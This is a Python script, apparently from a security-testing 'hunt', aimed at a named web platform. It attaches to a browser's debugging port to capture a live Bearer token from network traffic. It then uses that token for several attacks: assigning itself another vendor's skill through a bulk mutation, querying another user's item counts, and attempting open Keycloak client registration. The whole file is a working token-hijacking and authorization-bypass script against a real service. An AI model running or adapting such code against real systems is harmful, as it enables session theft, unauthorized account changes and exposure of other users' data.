"""Hunt round 2: bulk self-assign foreign skill (revert after), items
totalCount for OTHER user, Keycloak registration (standard payload).
Passive token listener with refresh."""
import json, time, urllib.request, urllib.error, sys, base64, glob
sys.stdout.reconfigure(encoding='utf-8')
import websocket

BASE = "http://127.0.0.1:9222"

def get(url, timeout=15):
    return urllib.request.urlopen(url, timeout=timeout).read()

targets = json.loads(get(BASE + "/json/list"))
mine = [t for t in targets if t.get("type") == "page" and "starshot.scilliance.com" in (t.get("url") or "")]
assert mine, "no tab"
socks = []
for t in mine:
    s = websocket.create_connection(t["webSocketDebuggerUrl"], timeout=10)
    s.settimeout(0.3)
    s.send(json.dumps({"id": 1, "method": "Network.enable", "params": {}}))
    socks.append(s)
tok = ""

def listen_token(seconds):
    global tok
    tok = ""
    end = time.time() + seconds
    while time.time() < end and not tok:
        for s in socks:
            try: raw = s.recv()
            except websocket.WebSocketTimeoutException: continue
            except Exception: continue
            try: m = json.loads(raw)
            except Exception: continue
            if m.get("method") != "Network.requestWillBeSent": continue
            req = (m.get("params") or {}).get("request") or {}
            for k, v in (req.get("headers") or {}).items():
                if k.lower() == "authorization" and v.lower().startswith("bearer "):
                    tok = v[7:]
            if tok: break
    return tok

print("passive listen...", flush=True)
assert listen_token(180), "no token"

def b64d(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
def exp_in():
    return b64d(tok.split(".")[1]).get("exp", 0) - int(time.time())
sub = b64d(tok.split(".")[1]).get("sub")
print("sub:", sub, "exp-in:", exp_in(), flush=True)
OTHER = "00185492-894c-4588-b1fa-dd6c72952397"
today = time.strftime("%Y-%m-%d", time.gmtime())
yday = time.strftime("%Y-%m-%d", time.gmtime(time.time() - 86400))

# foreign skill from trophy
mine_skills = {"25941", "35865", "30129"}
foreign = None
for line in open("tests/trophy_vendor_directory/vendor_201_directory.jsonl", encoding="utf-8"):
    rec = json.loads(line)
    for sk in rec.get("skills") or []:
        sid = str(sk.get("skillId"))
        if sid not in mine_skills and sid != "None":
            foreign = (sid, sk.get("skillName"))
            break
    if foreign: break
print("foreign skill candidate:", foreign, flush=True)

GQL = "https://task-viewer-service.scilliance.com/v0/graphql"

def http(method, url, body=None, timeout=30):
    r = urllib.request.Request(url, data=body, method=method)
    if body is not None: r.add_header("Content-Type", "application/json")
    r.add_header("Authorization", "Bearer " + tok)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)[:200]

def gql(opname, query, variables=None, timeout=30):
    if exp_in() < 45:
        print("token expiring, re-listening...", flush=True)
        listen_token(150)
    b = json.dumps({"operationName": opname, "query": query, "variables": variables or {}}).encode()
    return http("POST", GQL, b, timeout=timeout)

def show(label, st, t, n=800):
    print(f"\n{label} -> {st} : {t[:n]}", flush=True)
    return t

def read_own_skills(label):
    q = """query GetAnnotatorAccount($userId: String, $page: Int, $perPage: Int) {
      aamAnnotators(filter: {vendorId: [], skillId: [], status: "", nameContains: "", userId: $userId, sortBy: "", orderBy: "", full: true}, page: $page, perPage: $perPage) {
        accounts { userId skills { skillId skillName value certification } }
      } }"""
    st, t = gql("GetAnnotatorAccount", q, {"userId": sub, "page": 0, "perPage": 1})
    cur = None
    try:
        cur = json.loads(t)["data"]["aamAnnotators"]["accounts"][0]["skills"]
    except Exception:
        pass
    print(f"{label}: {cur}", flush=True)
    return cur

def bulk(users, updates, removals, label):
    q = ('mutation bulkSkillUpdate { aamUsersSkillBatchUpdate(body: {reason: "authz-probe", '
         'users: %s, skillRemovals: %s, skillUpdates: %s}) { modifiedUsers errors { error userRef } } }'
         % (json.dumps(users), json.dumps(removals), json.dumps(updates)))
    return show(label, *gql("bulkSkillUpdate", q), 700)

before = read_own_skills("BEFORE")
if foreign:
    bulk([sub], [foreign[0]], [], f"bulk ASSIGN foreign skill {foreign}")
    mid = read_own_skills("AFTER ASSIGN")
    bulk([sub], [], [foreign[0]], f"bulk REMOVE foreign skill {foreign[0]} (revert)")
    after = read_own_skills("AFTER REVERT")
    print("reverted to original:", after == before, flush=True)

# items totalCount for OTHER (2d window)
show("items totalCount OTHER", *gql("Dyn",
    "query Dyn($filter: ItemFilter!, $limit: Int) { items(filter: $filter, limit: $limit) { totalCount } }",
    {"filter": {"userIds": [OTHER], "dateRange": [yday + "T00:00:00Z", today + "T23:59:59Z"]}, "limit": 2}, timeout=70), 500)

# Keycloak registration retry (standard dynamic registration payload)
reg = {"redirect_uris": ["https://starshot.scilliance.com/"], "client_name": "authz-probe",
       "grant_types": ["authorization_code"], "response_types": ["code"], "scope": "openid",
       "token_endpoint_auth_method": "none"}
st, t = http("POST", "https://auth.scilliance.com/auth/realms/tag-crowd/clients-registrations/openid-connect",
             json.dumps(reg).encode(), timeout=20)
print(f"\nKEYCLOAK REGISTRATION v2 -> {st} : {t[:500]}", flush=True)
if st in (200, 201):
    try:
        d = json.loads(t)
        print("client_id:", d.get("client_id"), "secret present:", bool(d.get("client_secret")), "keys:", list(d.keys()), flush=True)
    except Exception:
        pass
for s in socks:
    try: s.close()
    except Exception: pass
print("\nDONE")
